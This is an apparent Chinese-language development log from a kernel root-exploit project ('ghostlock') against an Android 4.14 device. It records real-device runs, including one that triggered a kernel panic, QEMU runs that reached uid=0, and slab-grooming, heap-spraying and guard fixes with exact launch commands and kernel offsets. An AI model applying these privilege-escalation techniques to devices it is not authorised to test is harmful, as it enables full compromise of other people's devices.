  boot_id `549d7830-f0b9-4e07-9587-e8ed35f7e773`。
- `/dev/hwlog_exception`：crw-rw--w- root log，`exec 4>` 开写成功
  （HWLOG_OPEN_OK）；同 uid peer `/proc/<pid>/mem` 打开成功（MEM_OPEN_OK）；
  历史设备日志 seed fds 576/576。
- `/data/local/tmp` 无 `gl`、无 `.gl-boot-once`，`/tmp/.gl-boot-once` 不存在；
  `/dev/hwlog_exception` 上下文 `u:object_r:exception_device:s0`。
- 内核日志通道限制：`adb logcat -b kernel -d` 无输出，`adb shell dmesg`
  EPERM；kernel printk（panic/AVC/`UID root escalation!`）无法从 shell 采集，
  改靠 shared marker + adb 断连/重启/boot_id 判断。

### 阻断：ADB 在首次设备写入前 offline

- 只读预检后、执行 `adb shell 'ls -l ...'`/push 之前，adb shell 开始无响应
  （超过 600s 仍挂起），随后 `adb devices` 显示
  `192.168.1.4:5555 offline`；`ping 192.168.1.4` 100% 丢包；
  `adb reconnect`、`adb disconnect/connect`、`adb kill-server/start-server`
  均未能恢复（仍 offline）。
- 因此**本轮没有对设备执行任何写操作**：未 `rm` 标记、未 push、未 chmod、
  未运行 `--carrier-only`、未运行完整链；设备侧唯一操作是只读查询
  （`id`/`ls`/`cat`/peer mem open/hwlog open/`getprop`）。
- 需要用户唤醒/解锁设备、确认 Wi-Fi/无线 ADB 在线并重新 `adb connect`
  （或恢复 USB ADB）后，再执行已审查的 v2 计划：carrier-only 硬门
  （`RESULT=PASS` + `carrier_rc=-1/EADDRNOTAVAIL` + `hwlog fd>=0`）→
  一次 full chain，成功判据
  `HKIP-PID0-VERIFY PASS` + `write2/3 rc=0/0` + `B_PROOF_MARKER stage=1 uid=0 euid=0`
  （marker 缺失/EACCES 不单独判失败）。

### 22:03 设备短暂在线：push 与 carrier-only PASS

- 设备重新在线，boot_id 未变（`549d7830-...`），uptime 15260.66s；只读复检
  `MEM_OPEN_OK`、`HWLOG_OPEN_OK`。
- 清理 boot-once/proof 标记后 push 新设备二进制到 `/data/local/tmp/gl`，
  chmod 755；主机与设备 sha256 均
  `e30ab4917b436ff1ae4f75b687b57a892bd5f7f7ad625109c4db8489d416bfe8`。
- carrier-only 日志（存 `work/logs/dev-v8-carrier-r1.log`）：
  `[gl] CARRIER-ONLY ... hwlog fd=3` →
  `carrier landed on tid 21102 (carrier_rc=-1 errno=99)` →
  `RESULT=PASS ... carrier_rc=-1 carrier_errno=99 (Cannot assign requested address)`；
  并明确 `no sched_setattr -> the PI walk is NOT triggered and no kernel object
  is written`。实际进程 `21100 sh -c ...`、`21101 gl ... --carrier-only`。
- 读取日志后、确认/清理 carrier 进程前，ADB 再次 offline（5555 端口拒绝连接，
  reconnect 失败）。尚未确认 kill/进程消失，**full-chain 未执行**；
  重连后先查 boot_id/uptime 与 carrier 进程状态，再按计划执行 full。

## 九·三十三、真机 v8 r1（首次完整链）→ kernel panic；日志丢失；r2 修复方案（2026-12-17）

### 1. r1 真机执行

- 设备经 USB adb 上线（serial `HJS5T18A24021273`）；r1 前 boot_id
  `af6a1f7a-3eb1-4157-8ab5-e232b8444bfb`（16:22:10 用户请求重启后启动），
  uptime 4948s；设备二进制 `/data/local/tmp/gl` sha256
  `e30ab4917b436ff1ae4f75b687b57a892bd5f7f7ad625109c4db8489d416bfe8`
  （`ghostlock-dev-unix-null`，v8 设备 build）核对一致。
- 17:44:36 启动（实际命令含 `nohup`、无 `setsid`；`&` 把 `cd && rm && nohup ./gl`
  整串放入异步子壳）：
  `cd /data/local/tmp && rm -f full-v8-r1.log full-v8-r1.pid && nohup ./gl 0xffffffc000000000 0xffffffc080000000 </dev/null >/data/local/tmp/full-v8-r1.log 2>&1 & sleep 0.3; echo "PIDFILE=..."; ps -A | grep " gl"`。
  0.3s 时进程树正常：主 pid 10503 + 约 780 个 `gl` 子进程。
- 设备日志 `/data/local/tmp/full-v8-r1.log`：created 17:44:36.18、size 6289、
  mtime 17:45:55.98；panic 后**内容全为 0**（f2fs checkpoint 未含数据页；已 pull 到
  `work/tmp/devpull/full-v8-r1.devicefile`，6289 字节全零）。
- 启动 adb shell 阻塞 94s，17:46:10 返回；17:46:15 adb 无设备。
  17:46:26 `persist.sys.boot.reason.history` 记录
  `kernel_panic,fatal_exception,1797500786`（=17:46:26）；
  `sys.boot.reason` / `sys.boot.reason.last` = `kernel_panic,fatal_exception`；
  `sys.resettype` = `abnormal:AP_S_PANIC`；`ro.boot.bootreason` = `abnormal`。
  17:46:56 USB 重新出现；新 boot_id `d7a9ef4d-786d-48da-809a-8da1e8a2613a`；
  17:47:01 uptime 38.90s ⇒ 新内核约 17:46:22 启动。
- 重启后：无 `/data/local/tmp/.gl-boot-once`、`/tmp/.gl-boot-once`、
  `/tmp/proof-uid0.txt`、`/proof-uid0.txt`；无 `gl` 进程；shell uid=2000；
  `/data/local/tmp/gl` sha 仍为 `e30ab…`。**无成功标记**。

### 2. 判读与审查

- 两名新审查员（reviewer-capture / reviewer-kernel）独立复核；旧队友因上下文上限退役。
- 静态几何（Image-hma；banner 与设备 uname 同为 `4.14.116 #1 SMP PREEMPT Wed Jan 24 01:16:33 CST 2024`）：
  `SyS_setsockopt` 0x60 → `sock_common_setsockopt` 0x40 → `udp_setsockopt` 0x30 →
  `do_ip_setsockopt` 0x1b0，copy `add x0,sp,#0x38; mov w2,#0x108` ⇒ D_c=0x248；
  `SyS_futex` 0xa0 → `do_futex` 0x220（`stp -96`+`sub 0x1c0`），waiter `add x2, sp, #0xd0`
  ⇒ D_W=0x1f0；off=0x58，与 `glstage.c` 断言一致。`E-0x1d0` 是 HLK-AL00 参考，不是 HMA。
- 首要根因候选：**回收 miss / 目标页不是我们那页**。设备 `/proc/slabinfo` 可读
  （`mm_struct 396 396 896 36 8 : tunables 0 0 0 : slabdata 11 11 0`），但
  `/sys/kernel/slab/mm_struct/*`、`/proc/buddyinfo`、`/proc/kpageflags` 被 SELinux 拒绝；
  设备 build `GL_FIXED_GEOM` 使 `cache_slabs()` 恒 -1，`report_mm_cache()`/discard guard
  走 `slab_sysfs()`（sysfs）⇒ 设备上 `slabs` 恒 -1、guard **FAIL-OPEN**（QEMU 是 72→71 有效）。
  真机后台 Android 分配/释放 mm_struct、CPU2 为 A55 小核，可能破坏 v8 fixed-geometry 假设。
- 次级：首次 probe walk 的运行时几何/结构差异（静态自洽、概率较低）。carrier-only 已证明
  futex/carrier 路径与 mcast copy 不破坏自身栈帧；HKIP/SELinux/f2fs/hwlog 不参与首写。
- 6289B 按 QEMU 用户输出偏移约在 `DIAG after target emptied (tight)` 行末（~6178-6296B），
  说明两轮 ksnitch/两次 MM_LEAKED/固定窗口/tight spray 已执行；f2fs size/mtime 只是最后
  checkpoint，不能作为 panic 点。
- 需记录 `tight spray: af_unix=N`（旧设备日志见 512）；N=0/很小 ⇒ 即使 guard=1，
  “目标页归属”也未被证实。

### 3. r2 修复方案与实施（`work/diag/DEVICE-FIX-PLAN-R2.md`）

- 两审查员对 V9 给出 REQUIRED CHANGES；修复方案复核后**条件性 ACCEPT**（RC-A1/B1/B2/D1、
  R1-R4），小修已并入方案：
  * 捕获：`scripts/device-capture.py`，`adb -s SERIAL exec-out "tail -n +1 -f <log>"`；
    raw+时间戳、非阻塞 select（idle 不退出）、4h 上限、EOF/中断 flush+fsync；启动前清空日志，
    READY 握手（READY 为第 1 行），启动后到结束前不发设备命令；启动用
    `cd /data/local/tmp || exit 1; setsid ./gl ... </dev/null >>log 2>&1 &`（host 后台）。
  * 无害自检（2026-12-17）：8 paced + READY + 200 burst = 209 行；host raw 与设备文件
    `cmp` **BYTE_IDENTICAL**；paced 行到 host 延迟中位 **29.4ms** / max **37.4ms**；
    `setsid` 形态 adb shell **0.031s** 返回、6s 后进程仍写日志；临时文件已清理；未运行 exploit。
  * guard 修复（`exploit/tools/ghostlock.c`）：`GL_DEVICE_BUILD` 下 `slab_sysfs()` 改读
    `/proc/slabinfo`（缓存 fd，单次读解析；slabs←num_slabs、total_objects←num_objs、
    objects←active_objs；不映射 object_size）；`report_mm_cache` 保存
    `g_last_mm_total`/`g_last_mm_objects`；guard 设备 **fail-closed**
    （pre<=0/post<=0/post>=pre ⇒ `g_reclaim_ok=0`，在 hwfd/pid 门之前
    `ABORT-NO-DISCARD` exit(3)）；设备跳过 tight-spray 与第二次 burst 之间的纯诊断 report
    （保留 guard post 与 after target emptied）；QEMU sysfs 路径不变。
  * pre-walk 延迟（`exploit/src/glstage.c`）：`carrier landed` 后、`sched_nice` 前加
    `GL_PREWALK_DELAY_MS=200`（仅设备目标；`g_carrier_only` return 之后）；
    新增 QEMU 回归目标 `ghostlock-scap-null-d200`。
  * 文档更正：V9 P1/P2/P3/§1、`geom.h`/`GEOMETRY-DEVICE` 的 E-0x1d0 归属、
    `ghostlock.c` 旧注释（/proc/slabinfo 可读、sysfs 被拒；num_objs 为 cache-wide）。
- 新二进制 sha（2026-12-17 18:32）：
  * `ghostlock-dev-unix-null` `516d8fbcf87238e77c50674d3d527cbe7e17e31a45b22803f154e77a67175081`
  * `ghostlock-scap-null` `03d67a3ad00f3eac6faa33a5786d69dc2c0d6296db715c4576e3c674f148514d`
  * `ghostlock-scap-null-d200` `3b7cfbca4518274361780cad207e4ee48e9fd2c2efe28c5161ad9d12eedab077`
  * `ghostlock-scap-null-hkipneg` `12f459fd6f6837f367a009d8c39a442f0742493004548f4df6ef890e276c1e9a`
  * `ghostlock-scap-null-neg` `a16b1ba03960e5493bb651cf0eca74ca726ee85e9bf6289f53b1a55f1b356dd8`
  * `scripts/verify-offsets.py`：rebuilt-kernel layout matches；device offsets 差异已知且未改。
- QEMU 回归（新构建）：
  * `work/logs/scap-null-v10-r1.log`：**SUCCESS**（601s，guard `mm slabs 71 -> 70 ok=1`，
    `hit_copy=frag`，`HKIP-PID0-VERIFY PASS`、`write2/3 rc=0/0`、
    `B_PROOF_MARKER stage=1 uid=0 euid=0 gate_fd=4`、`CLEANUP(bootid-restore)`，无 panic）。
  * `scap-null-v10-d200`：**SUCCESS**（349s；guard `mm slabs 72 -> 71 ok=1`；`hit_copy=frag`；
    `HKIP-PID0-VERIFY PASS`、`write2/3 rc=0/0`、`B_PROOF_MARKER stage=1 uid=0 euid=0 gate_fd=4`、
    `CLEANUP(bootid-restore)`，无 panic）。
  * 之后仅做注释更正并重建（18:53）：dev `a8c7e28ecdcff0afefed33f65e6d2da438b53510b7b1e0eb7a1ba9417d1af850`、
    scap-null `1425e74d412de188302e1d48eb922f258b6591c4777d9f187c8b82b94e31c71e`、
    d200 `f37678cd0f6154d85bf0f9e76281fbbab019b3b2f72a176848efb9bd5f7961b2`；
    与 18:32 构建的 `.text`/`.rodata` 完全一致（仅 DWARF 行号差异，注释改动不改代码）；
    QEMU r1/d200 证据对应 18:32 构建（功能相同）。
  * 第二轮 scap-null 未跑（r1 已覆盖 guard 变更；可按需补）。
- r2 真机尚未执行：d200 已 SUCCESS；reviewer-kernel 已 ACCEPT（2 个前置项：runbook 建空文件已修、
  d200 已过）；等 reviewer-capture 最终复核后即可 push 当前设备二进制
  `a8c7e28e…`（= 18:32 `516d8f…` + 仅注释改动，.text/.rodata 相同）并按 runbook 跑 r2。

## 九·三十四、真机 v8 r2（修复后首次捕获+guard）→ clean failure `ABORT-NO-DISCARD`（2026-12-17）

### 1. r2 执行（严格按 `handoff/RUNBOOK-R2.md`）

- 预检（19:05:42）：USB adb `HJS5T18A24021273` 在线；boot_id
  `d7a9ef4d-786d-48da-809a-8da1e8a2613a`（r1 panic 后的 boot，未变）；无 marker/proof/gl 进程；
  `/proc/slabinfo` 可读（`mm_struct 396 396 896 36 8 ... slabdata 11 11 0`）；
  `setsid`/`tail` 存在；`persist.sys.boot.reason.history` 仍为 r1 的 kernel_panic 记录。
- push 新设备二进制 `ghostlock-dev-unix-null`：
  `exploit/build/ghostlock-dev-unix-null` = 设备
  `/data/local/tmp/gl` = `a8c7e28ecdcff0afefed33f65e6d2da438b53510b7b1e0eb7a1ba9417d1af850`（核对一致）。
- 建 0 字节日志 `/data/local/tmp/gl-full-r2.log`；启动 host capture
  （`scripts/device-capture.py HJS5T18A24021273 .../gl-full-r2.log work/logs/dev-v8-full-r2.raw
  work/logs/dev-v8-full-r2.log --timeout 14400`）；READY 握手（`[host] CAPTURE-READY 1797505555`
  为 raw 第 1 行，READY_OK）；19:05:58 以
  `cd /data/local/tmp || exit 1; setsid ./gl 0xffffffc000000000 0xffffffc080000000 </dev/null >>/data/local/tmp/gl-full-r2.log 2>&1 &`
  启动；之后运行期未发任何设备命令。
- 进程 19:07:03（gl 启动后约 65.2s）以 `[groom] ABORT-NO-DISCARD ... guard=0` exit(3)；
  主机捕获在 19:09 因会话结束被中断（`interrupted=True`，最后一行完整）；raw 7516 字节，
  与 pull 回的设备文件 `work/tmp/devpull/full-v8-r2.devicefile` **BYTE_IDENTICAL**
  （sha256 `e2332015dc982fd75e85b6d95718354d4dd9b15a5423cc23c98b133bd97b63fd`）。
- 设备状态：boot_id 未变（无 panic/重启）；无 `.gl-boot-once`/proof；无残留 gl 进程；
  `/data/local/tmp/gl-full-r2.log` 保留 7516 字节；设备仍在线。

### 2. r2 主机日志关键序列（`work/logs/dev-v8-full-r2.log`）

- 捕获与 ksnitch 正常：`[gl] syms: disabled`；两轮 ksnitch 成功（live child
  mm=0xffffffc3ea126200；target child pid=28728 mm=0xffffffc00ffdc280，
  `pre=35`；`[leak] S=0xffffffc00ffd8000 slot=19/36 stride=896 full=0`）。
  20s hold、post=36、ballast=1152、seeds=16x36 均正常；`before free: total_objects=2876 slabs=239`。
- 异常 1：`[reclaim] tmpfs mount failed (errno=2); using /tmp/xattrspray as-is`
  随后 `[reclaim] spray armed=0`（无 `tight spray` 行、无 `fixed window` 行）。
- fixed release window 正常执行（`A memfd=2500 open for pid=28728; target inuse=1 held until close`
  → 13.5s 后 guard）；`[groom] discard guard: mm slabs 239 -> 239 ok=0`，
  `total_objects 2876 -> 2876 objects 2800 -> 2704`；
  随后 `ABORT-NO-DISCARD`（未进入 carrier/walk，无 panic）。
- 后续 blanket release（seeds/held 等）使 `after spray: total_objects=2336 slabs=200`
  （与目标 slab 无关的 39 个 slab 丢弃，证明设备上 mm_struct slab 丢弃路径本身可用）。

### 3. 根因分析（R3 修复方案见 `work/diag/DEVICE-FIX-PLAN-R3.md`）

1. **设备 build 关闭了 AF_UNIX tight spray（确定）**：`ghostlock-dev-unix-null` 定义
   `GL_FORCE_UNIX_SPRAY=1` 且未定义 `GL_XATTR_DIR`（默认 `/tmp/xattrspray`）。
   `g_xattr_armed` 仍要求 `xattr_spray_prepare()==0 && xattr_spray_arm()==0`，而 arm
   会在 `GL_XATTR_DIR` 下创建 256 个文件；设备上 `/tmp/xattrspray` 无法创建（mount ENOENT、
   open ENOENT）⇒ armed=0 ⇒ `if (g_xattr_armed)` 整块被跳过，AF_UNIX 4096 报文 tight spray
   从未执行（QEMU 的 `/tmp` 可写，所以 armed=1、af_unix=4096；旧设备 build 显式
   `GL_XATTR_DIR=/data/local/tmp/glx` 曾 armed=1）。即使回收成功，也没有 datagram 去接
   被丢弃的 order-3 块。
2. **fixed-geometry 目标 slab 在 20s hold 期间暴露给后台 mm_struct 分配（高概率）**：
   pre[0..34] 后 fork 的 leaker A（ksnitch 子进程）占目标 slab 的首/中 slot；在 A 之后、
   post[0..35] fork 之前有 ksnitch 扫描（~3s）+ 无条件 `sleep(20)`，期间 A 所在 slab 最多有
   35 个空闲 slot 且是 CPU2 的当前 slab（c->page）。真机 Android 后台在 CPU2 上 fork 新 mm
   时会从同一 slab 取对象（外部常驻对象），目标 slab 永远无法清空 ⇒ close memfd 时不丢弃。
   QEMU 无后台并发所以 slot 0/22 都能过。另：设备 `/proc/slabinfo` 显示 mm_struct cache 存在
   order-0 回退 slab（before free: 2876 objects / 239 slabs = 60x36 + 179x4），fixed 几何的
   目标 slab 本身经 slot=19/36 证实为 order-3，但混阶 slab 会改变 ballast push 计数；
   分析显示除 p=0 边界外 drain 仍落在 16 次 drain push 内，暂不改几何/计数。
3. r2 的 guard 正确 fail-closed，避免了 r1 的无保护 walk/panic；设备日志完整存证。

### 4. r2 结论

- r2 = **clean failure**（`ABORT-NO-DISCARD`，guard=0），无 panic、boot_id 未变、无成功标记。
- 下一步：按 `DEVICE-FIX-PLAN-R3.md` 修复（AF_UNIX spray 在设备上真正 arm + A 后立即 fork
  post 消除暴露窗口）→ 独立审查 → 构建/QEMU 回归 → r3 真机。

### 5. R3 修复实施与 QEMU v11 回归（2026-12-17）

- 方案 `work/diag/DEVICE-FIX-PLAN-R3.md`（rev3）经两名独立审查员 **ACCEPT**（Fix A：
  GL_FORCE_UNIX_SPRAY 下 prepare/arm/xattr_spray 不再依赖 /tmp/xattrspray；Fix B：defer
  ksnitch `go`，A fork 后立即 fork post[0..35]；Fix C：设备 guard pre 采样移到 close 前
  缓存 fd 读取，并要求 slabs 降 + total_objects 降 ≥36；Fix D：release 重排为先 kill A
  +2×drop_active_mm（目标 slab 仍满），再 kill pre/post，然后 16 push → pre 采样 → close，
  部分释放后暴露 <1s）。
- 已实施并重建（`exploit/tools/ghostlock.c`）；新 sha256：
  * `ghostlock-dev-unix-null` `998226ff7fb09ad9d6d2486619814a77f115164c8d04b86226486d6046f3e5b5`
  * `ghostlock-scap-null` `f7b27ed980d9b355554191f6e40137cbeee27879c9673c7ba91a9f0d916b5b9c`
  * `ghostlock-scap-null-d200` `6fe87ec65206c293718ab26b111667fc3decf39aa5f84b41430e81c16bf5ca48`
  * 编译矩阵另包含 `ghostlock` `18fbf80b…`、`ghostlock-memfd` `6b53bf46…`。
  * `scripts/verify-offsets.py`：110/110 checks passed（rebuilt-kernel layout matches）。
  * initramfs：`build/initramfs-v11.cpio.gz`（内嵌 scap-null sha 核对 MATCH）、
    `build/initramfs-v11-d200.cpio.gz`（embedded sha 核对 MATCH）；v10 文件保留未动。
- QEMU v11 回归（`work/tmp/run-v11-qemu.sh` 顺序执行，日志 `work/logs/scap-null-v11-*.log`，
  统计 `work/logs/v11-qemu-stats.txt`）：
  * `r1`：**SUCCESS**（92s；armed=1；tight spray af_unix=4096；fixed window released=70
    drain pushes=16；guard `mm slabs 72 -> 71 ok=1`，total_objects 2592→2556（-36）；
    hit_copy=frag；HKIP-PID0-VERIFY PASS；write2/3 rc=0/0；
    B_PROOF_MARKER stage=1 uid=0 euid=0；CLEANUP；无 panic）。
  * `d200`：**SUCCESS**（329s；armed=1；af_unix=4096；fixed window released=70
    drain pushes=16；guard 72→71 ok=1，total_objects 2592→2556（-36）；hit_copy=frag；
    HKIP-PID0-VERIFY PASS；write2/3 rc=0/0；B_PROOF_MARKER stage=1 uid=0 euid=0；
    CLEANUP；无 panic）。
- 下一步：按 `handoff/RUNBOOK-R3.md` 执行真机 r3（push dev binary `998226ff…`）。

### 6. 真机 r3（Fix A/B/C/D 后）→ clean failure：leaker A 的 KernelSnitch 失败（2026-12-17 19:52-20:03）

- 按 `handoff/RUNBOOK-R3.md`：预检通过（boot_id 仍 `d7a9ef4d…`、无 marker/proof/gl、
  `/data/local/tmp/gl` 旧 `a8c7e28e…`、`gl-full-r2.log` 7516B 保留）；push 新设备二进制
  `998226ff7fb09ad9d6d2486619814a77f115164c8d04b86226486d6046f3e5b5`（核对一致）；
  建 0 字节 `gl-full-r3.log`；host capture 启动，READY 握手 OK（raw 第 1 行 READY）；
  19:52:36 `setsid ./gl ... &` 启动；运行期未发设备命令。
- 时间线（主机 `work/logs/dev-v8-full-r3.log` / `.raw`，raw 8349B 与 pull 回设备文件
  `work/tmp/devpull/full-v8-r3.devicefile` BYTE_IDENTICAL，sha256
  `e3d5b6e14fbace55180f2f7dacde1ee09b4ab00445047b8322ad2c2c8e7f2c08`）：
  * live child B 的 ksnitch 成功：`full match at base 0xffffffc000000000 after 1/252`，
    `best=15/15 mm=0xffffffc08168de80`（该地址在 32KB slab 网格上：slot=27/36），
    `MM_LEAKED`，`[groom] fixed geometry ...`。
  * pre[0..34] → A（ksnitch leaker，defer go）→ post[0..35] → go 后，A 的 ksnitch：
    `pile attempt 1 latency=7682 (14.8x)`；`C: confirmed: 19`（19 条约束，ns3 均为
    180k-320k），但全 252 基址扫描（每个 attempt 约 3.4 分钟）三次均
    `best=4/19 mm=0xffffffcdd03be900` → `candidate rejected`。
  * 三次内部 attempt 全失败：`KernelSnitch attempt 1 failed state=-2 mm=0` →
    `[leak] FIXED-GEOM: outer A retry disabled; aborting this boot ...`；gl 退出，
    未进入 reclaim/walk；无 panic、boot_id 未变（`d7a9ef4d…`）、无 marker/proof/gl 残留。
  * 注入后 `/data/local/tmp/gl-full-r3.log` 8349B 保留；`gl-full-r2.log` 保留。
- 判读（高置信）：A 的 mm_struct 不在 ksnitch 的 32KB-slab 网格上 ⇒ **A 落在 order-0 回退
  slab**（4 objects/4KB）。依据：
  1. live child B 地址 `0xffffffc08168de80`：`(mm mod 32768)/896 = 27`，是 order-3 slab 网格点；
     A 则从未出现 full match。
  2. 若约束真实（19 条确认碰撞），真 mm 应满足全部 19 条；但网格 max 仅 4/19。随机网格候选
     （约 1.6e9 个）在 19 条独立 1/1024 哈希下的最大匹配期望正是 4-5，说明真 mm 不在网格上
     （或约束全假；但 B 刚成功且三次 attempt 结果一致）。
  3. 内存/混阶证据：r3 预检 `MemFree 82MB`（r2 为 227MB）、`mm_struct 537 active / 668 total /
     63 slabs`（可分解为 19×order-3 + 44×order-0 等混阶；`allocate_slab` order-3 尝试
     不回收内存，MemFree 低/碎片时回退 `s->min`=order-0/4 objects）。
  4. 该失败是 fail-closed（无 panic）；但说明真机上 **目标 mm_struct slab 可能是 order-0**，
     后续 fixed 几何/reclaim/32KB 页布局都要求 order-3（36 objects，且 fake donor/FT 在
     S+0x1000/S+0x1400，超出 4KB 页）。
- 下一步（R4 方案）：1) 无害设备探针验证在 fork 前把 mm_struct 分配拉回 order-3 的 shaping
  办法（读 `/proc/slabinfo` 的 slabs/num_objs 增量判断新 slab 阶：+1 slab & +36 objects =
  order-3，+4 = order-0）；2) 可选扩展 ksnitch 网格覆盖 order-0 以便快速识别/早停；
  3) 在 fixed-geom pre/A/post 连续 fork 前加入“order-3 shaping + 探测/对齐”步骤；
  4) 独立审查 → QEMU 回归 → r4 真机。

### 7. 真机 r4（用户授权重启设备后，R3 二进制 998226ff…）→ clean failure `ABORT-NO-DISCARD`（2026-12-17 20:14-20:19）

- 用户授权重启一次设备清理后台：`adb reboot`（20:08:46）；重启后新 boot_id
  `e00cbb0a-6f23-4a80-828c-8a2fe4404cc7`，boot reason `reboot,adb` / `normal:COLDBOOT`。
  预检（20:14:01，uptime 299s）：MemFree **894660 kB**（r3 时 82MB）、MemAvailable 2.6GB、
  `mm_struct 432 432 896 36 8 ... slabdata 12 12 0`（12×36，纯 order-3）；无 marker/proof/gl；
  `/data/local/tmp/gl` 仍 `998226ff…`（R3 二进制）；r2(7516B)/r3(8349B) 日志保留。
- 按 RUNBOOK-R3 协议用新文件名 `gl-full-r4.log` / `dev-v8-full-r4.*` 执行（READY_OK，
  20:14:41 `setsid ./gl ... &`；运行期未发设备命令）。
  * live child B ksnitch：`full match at base 0xfffffff300000000 after 205/252`，
    `best=11/11 mm=0xfffffff42bd9b800`（`(mm mod 32768)/896 = 16`，order-3 网格）→ MM_LEAKED。
  * fixed geometry；pre[0..34] → A（ksnitch）→ 早 fork post[0..35] → go；A ksnitch：
    `full match at base 0xfffffff040000000 after 194/252`，`best=18/18 mm=0xfffffff18ec40000`
    （`(mm mod 32768)=0`，slot 0/36；坐标为准 order-3 或 32KB 对齐 order-0 不能仅凭地址区分）。
  * `[groom] target child pid=23691 pre=35`；`leaker early pin: 1025/1025 -> cpu 2`；
    `post=36`；`ballast: 1152`；`seeds=16x36`；
    `before free: total_objects=2884 slabs=361`（分解：45×order-3 + 316×order-0）；
    `spray armed=1`（Fix A 生效）；`fixed-geom prefill: 13/13`；
    `DIAG before fixed release window: total_objects=2884 slabs=361`；
    `A memfd=2500 open`。
  * release（Fix D：kill A + 2×drop_active_mm ≈ 8.9s → kill pre/post → 16 pushes → Fix C 采样 →
    close）：`tight spray: af_unix=4096`（Fix A 生效；`order3 free after -1` 因设备
    `/proc/buddyinfo` 被拒）、`fixed window: released=70, drain pushes=16`；
    `discard guard: mm slabs 361 -> 361 ok=0`，`total_objects 2884 -> 2884 objects 2709 -> 2709`
    → `ABORT-NO-DISCARD`（未进入 walk、无 panic）。
  * blanket release 后 `after spray: total_objects=2384 slabs=236`（Δ=-500 objs/-125 slabs；
    分解 x：36x+4(125-x)=500 ⇒ **x=0**：被丢弃的 125 个全是 order-0，无任何 order-3 被丢弃）。
  * 设备状态：boot_id 未变、无 marker/proof/gl；`gl-full-r4.log` 7358B 保留，raw 与 pull 回
    设备文件 BYTE_IDENTICAL。
- 判读：
  1. Fix A/B/C/D 在真机均生效（armed=1、af_unix=4096、fixed window、Fix C close 前采样）。
  2. guard=0 且 pre/post 的 total/slabs/objects 完全不变：目标 slab 在 close 时未发生
     discard；且 blanket release 的 125 次丢弃全为 order-0，目标 order-3 slab 在 CPU2
     chain 上若已空必会被 seeds 的 132+ 次 push 排空/丢弃，却没有 ⇒ 目标 slab 在 release
     结束时仍含至少 1 个存活对象（或 A 对象因残留引用未释放）。
  3. 可能原因：
     (a) **目标 slab 被复用的 partial slab 污染**（reviewer 早先指出的残余风险）：
         A fork 前的 live-child B 的 ksnitch 窗口长达 ~71s（r3 是 12s，因本次 base 搜索 205/252）；
         期间 CPU2 上后台/系统 fork 会在 CPU2 c->page / partial 链/node partial 上留下
         带外部存活对象的 slab；pre[0..34]+A+post 的分配因而可能复用这些 partial slab，
         目标 slab 含非本次窗口对象 ⇒ 永不 inuse=0。
     (b) 目标实际为 32KB 对齐的 order-0 slab（slot 0 巧合）也只能丢弃 4 objects，但 guard
         也未见任何 slabs 变化，说明同样被外物/引用卡住。
     (c) A 的 mm_count 有残留 borrow，close 不触发 free_mm；但 Fix D 在目标满时做了
         2×drop_active_mm，概率较低。
  4. 设备 mm_struct 在本次运行中新分配 8 个 order-3 + 26 个 order-0 slab（运行前 12 个
     全 order-3，运行后 20 order-3 + 26 order-0）⇒ 真机新 slab 分配大量回退 order-0；
     仅靠重启无法保证目标 slab 为新鲜 order-3。
- 下一步 R4（见 `work/diag/DEVICE-FIX-PLAN-R4.md`）：
  * 先用无害设备探针（只读 /proc + fork 测试子进程 + 内存/AF_UNIX shaping）测量如何让
    mm_struct 新 slab 稳定为 order-3，以及需要多少 dummy 分配才能排空 partial 链；
  * 在 exploit 中把 fixed 几何的 pre/A/post 紧接在 burn + shaping/align 之后分配
    （把耗时数分钟的 B ksnitch 移到 pre/A/post 之后，避免 71s 后台漂移），并用新增 dummy
    batch 自适应地把 partial 列表排空并确认新鲜 order-3 slab 已分配，再连续 fork
    pre/A/post；设定 fail-closed（无法确认 order-3 时优雅中止，不进 walk）。

### 8. R4 阶段一无害探针结果（2026-12-17，`order3_probe` sha `6a9482e5…`）

- 探针经两审查员 ACCEPT 后 push 到 `/data/local/tmp/order3_probe`（sha 核对一致），
  设备侧 `timeout 180` 运行；输出 `work/logs/order3-probe-raw.log` / `-full.log`；
  结束后 `NO_RESIDUE`、boot_id 未变、MemFree ~560MB。
- `raw`：40 次 fork 未新增 slab（从现有 partial/CPU 空闲槽分配；`free_node` 101→67）。
- `full` 关键结果：
  * 64MB shape 后 40 fork 仍只用了 partial 空闲槽（dslabs=0）；**128MB shape 后** 40 fork：
    `dslabs=+1 dtotal=+36 d_o3=+1 d_o0=+0`（首个新 slab 为 order-3）。
  * AF_UNIX 48832B 报文 64 轮共 21760 次 send/recv（协商 sndbuf/rcvbuf 16MB），之后 40 fork
    仍 dslabs=0（partial 未排空）；该路径不必需。
  * adaptive（128MB shape 后 32 dummy/批）：
    #01/#02 排空 partial（dslabs=0，free_node 15→8→0）；
    #03/#04 各 `dslabs=+1 d_o3=+1 d_o0=+0`（累计 2 个新鲜 order-3，128 dummies）；
    validation batch 32：`dslabs=+1 d_o3=+1 d_o0=+0` PASS；
    **sim-73 burst**（pre35+A+post36+B）：`dslabs=+2 dtotal=+72 d_o3=+2 d_o0=+0`
    → PASS（aligned_ok=1；只证明新 slab 阶数）。
  * 全部 160 个 align/validation dummy 期间无 order-0 回退；free_node 始终为 0。
- 结论/参数锁定：设备需 **128MB touch+munmap shaping**（受 MemFree/MemAvailable 安全阈值）；
  align 用 32/batch、累计 ≥2 个新鲜 order-3 且无 order-0、再 32 验证 batch、dummy 上限 768
  （含验证）；按 `(MemFree-100MB)/256kB` 与 MemAvailable 余量限制存活 dummy 数。
  Stage-2 按 `DEVICE-FIX-PLAN-R4.md` rev3/rev4 实施（最终 diff 再经两审查员复核）。

### 9. R4 Stage-2 实施与 QEMU v12 回归（2026-12-17）

- 最终 diff（`work/diag/R4-DIFF-SUMMARY.md`）经两审查员 **ACCEPT**。实现见
  `exploit/tools/ghostlock.c`：`child_close_inherited_fds_except`/`g_gate_fd`/
  `child_close_gate_fds`；`order3_shape_mem/align_stat_read/order3_align_before_pre/
  order3_burst_check/gate_release`；`start_ksnitch_child(..., int gate_rd)` pipe 阻塞门；
  fixed 新顺序：burn → (pin CPU2) → R4 setup（sh2/align 数组/预创建 A/B gate pipe）→
  align（128MB shape + 32/batch，acc_o3≥2 且无 order-0 + 32 validation）→
  pre[0..34] → A → post[0..35] → B 连续 73-fork burst → burst slabinfo 校验（要求新增
  slab 全 order-3）→ 释放 A gate → A ksnitch → A 网格检查 → hold 20s → pin A →
  释放 B gate → B ksnitch → B 网格检查 → ballast/seeds → Fix D release → Fix C guard →
  tight spray → walk。失败走 `fail_after_burst`（kill/reap A/B/pre/post，关 gate fd，
